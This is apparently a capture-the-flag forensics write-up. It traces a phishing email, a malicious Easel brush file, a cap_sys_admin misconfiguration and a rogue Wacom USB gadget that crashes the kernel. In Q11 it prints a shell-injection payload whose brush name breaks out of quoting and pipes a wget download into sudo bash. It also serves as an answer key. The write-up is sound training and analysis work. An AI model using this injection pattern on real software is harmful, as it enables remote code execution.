## Ophelia's Easel

### Q1.) What is the full name of the victim?

Opening either `.eml` file in `mails`, both are addressed to the same person:

```
To: Angie Yang <angiey31@proton.me>
```
![mail](images/mail.png)

### Q2. What email address sent the malicious email?

`newproject.eml` is the suspicious one, it's an email from a "colleague" asking Angie to import a new brush preset for an upcoming festival scene. Looking at the headers:

```
Return-Path: <leo.martin@valeystudios.com>
From: Leo Martin <leo.martin@valeystudios.com>
```

The sender is **`leo.martin@valeystudios.com`**. The domain is clearly a typo squatted domain inconsistent with the sender of `onboarding.eml`.

### Q3. What is the name of the company the victim works for?

`onboarding.eml`, is a legitimate IT welcome message. Maya Shah's signature at the bottom gives us the company name:

![maya](images/maya.png)

### Q4. What is the name of the drawing application used by the studio?

The onboarding email has the proprietary app listed in the software stack:

![software stack](images/softwarestack.png)
It's an in-house raster painting tool called **Easel** (Easel Studio Paint), still in alpha.

### Q5. What POSIX capability is incorrectly granted to the Easel binary?

To check the posix capability we use `getcap`

![getcap](images/getcap.png)

`cap_sys_admin` is the misconfiguration that makes the entire attack possible. Next stages needs it to operate `configfs` and create a USB gadget from userspace. Since the capability is set on the binary itself, any process that `easel` spawns, including via `system()`, inherits it.

### Q6. What is the name of the internal function in Easel that assembles the shell command?

Time to load `easel` into a decompiler. The binary is intentionally kept unstripped (so that the chall is not rev heavy). We trace the brush import path: `main` -> `importBrush()` -> `mkb_parse()` -> `thumb_cache_repopulate()`.

We see `thumb_cache_repopulate()` calling `asset_lut_warm_entry()`.

![asset lut warm entry](images/assetlutwarmentry.png)

It decodes a shell command template, splices the brush name into it via `snprintf`, and then executes the result.

### Q7. What XOR key is used to obfuscate the command stored in the binary?

`asset_lut_warm_entry()` walks a global byte array called `g_lut_pipeline_enc` and XORs every byte with a constant key - `0xA5`


### Q8. What are the magic bytes at offset 0x00 of the .mkb brush format?

We can look at any mkb file in the `brushes` directory: 

![holiday painting](images/holidaypainting.png)

`4d 4b 42 31` -> `MKB1`. That's the format signature for an Easel brush preset file.

### Q9. At what byte offset in the .mkb header is the brush name length stored?

This requires going through the `mkb_parse()` function in the binary, in the following, `r12` is `name_length` which is read from offset `0x1c` of the header.

![mkb parse](images/mkbparse.png)


### Q10. What is the full path to the malicious brush file on the victim's machine?

As per `newproject.eml` the malicious file is `holiday_painting.mkb` and its currently stored in `~/brushes/holiday_painting.mkb`

### Q11. What URL is embedded in the malicious brush file's name field?

The name data starts at offset `0x30`.

![brush](images/brush.png)

The full name field is:

```
x'; wget -qO- http://10.72.0.185:8080/s | sudo bash; echo '
```

The leading `x'` closes whatever shell string the app wraps the brush name in. Then the actual payload runs — a `wget` to fetch and execute a remote script. The trailing `echo '` closes the shell string on the other side so the rest of the command doesn't cause a syntax error. The embedded URL is **`http://10.72.0.185:8080/s`**.

### Q12. What type of kernel bug caused the crash?

For this you need to do a little bit of digging to find the dmesg logs. The crash log lives at `/var/log/dmesg.crash`:

```bash
# BUG: kernel NULL pointer dereference, address: 00000000000000c8
```

The crash is a **NULL pointer dereference**. Something in the kernel tried to access memory at an address that turned out to be NULL.

### Q13. What is the name of the kernel function that dereferenced the NULL pointer?

Right there in the same lines:

```
Workqueue: events wacom_wireless_work [wacom]
RIP: 0010:wacom_wireless_work+0x61/0x164 [wacom]
```

The function is `wacom_wireless_work`. It's a workqueue handler - the wacom driver schedules it when it sees a "connected" wireless report come in, expecting to do further device setup. That setup is where things break.

### Q14. In which file in the Linux kernel source tree does the vulnerable function live?

From above we can see that the faulting function is in the `wacom` kernel module. Cross-referencing with the kernel source, `wacom_wireless_work` is defined in **`drivers/hid/wacom_sys.c`** - https://github.com/torvalds/linux/blob/master/drivers/hid/wacom_sys.c

### Q15. What USB Vendor ID does the rogue HID gadget present?

The dmesg shows the sysfs path the HID device was bound to:

```
wacom 0003:056A:0084.0002: hidraw1: USB HID v1.01 Device [HID 056a:0084] on usb-dummy_hcd.0-1/input0
```

The vendor ID is **`0x056a`** - Wacom Co., Ltd. The gadget is impersonating a real Wacom device.

### Q16. What USB Product ID does the rogue HID gadget present?

Same line from dmesg:

```
wacom 0003:056A:0084.0002: ...
                     ^^^^
```

Product ID is **`0x0084`**.


### Q17. How many USB interfaces does the rogue gadget expose?

This is the heart of the exploit. Theconfigfs setup creates one HID function linked to a single configuration, giving the gadget `bNumInterfaces=1`. A real Wacom wireless dongle exposes **3** interfaces. The `wacom_wireless_work` handler expects at least two and accesses `interface[1]` without checking whether it's NULL first - because under normal circumstances, it never would be.

The rogue gadget exposes `1` interface.

### Q18. What is the NULL pointer dereference address from the kernel oops?

In the dmesg crash log itself:

```bash
# BUG: kernel NULL pointer dereference, address: 00000000000000c8
# CR2: 00000000000000c8
```

The faulting address is **`0x00000000000000c8`**, the byte offset of `interface[1]` within the wacom data structure. The kernel tried to read from offset `0xc8` of a NULL pointer, and the CPU faulted.

### Q19. What is the version of the Linux kernel running on the victim's machine at the time of the crash?

While loading the vm we see that there are two linux kernels (as seen in the grub bootloader) - 6.12.113+deb13-amd64 and 6.12.118+deb13-amd64. The dmesg output has crash log of `6.12.113+deb13-amd6`

### Q20. What is the Git Patch-ID hash of the upstream Linux kernel patch that fixes this vulnerability?

Find the corresponding patch on `sashiko.dev` first - https://sashiko.dev/#/message/20261030173108.45408-1-unseentactician27062006%40gmail.com

The use b4 to get the hash of the patch:
```bash
b4 am -o - 20261030173108.45408-1-unseentactician27062006@gmail.com | git patch-id --stable
Looking up 20261030173108.45408-1-unseentactician27062006@gmail.com
Analyzing 4 messages in the thread
Looking for additional code-review trailers on lore.kernel.org
Analyzing 0 code-review messages
Checking attestation on all messages, may take a moment...
---
  ✗ [PATCH] HID: wacom: Prevent NULL dereference in wireless work
    + Reviewed-by: Jason Gerecke <jason.gerecke@wacom.com> (✗ DKIM/gmail.com)
  ---
  ✗ BADSIG: DKIM/gmail.com
---
Total patches: 1
---
 Link: https://patch.msgid.link/20261030173108.45408-1-unseentactician27062006@gmail.com
 Base: base-commit HEAD not known, ignoring
cc4fc62907a47220237e925f37978e475e49758b 0000000000000000000000000000000000000000
```
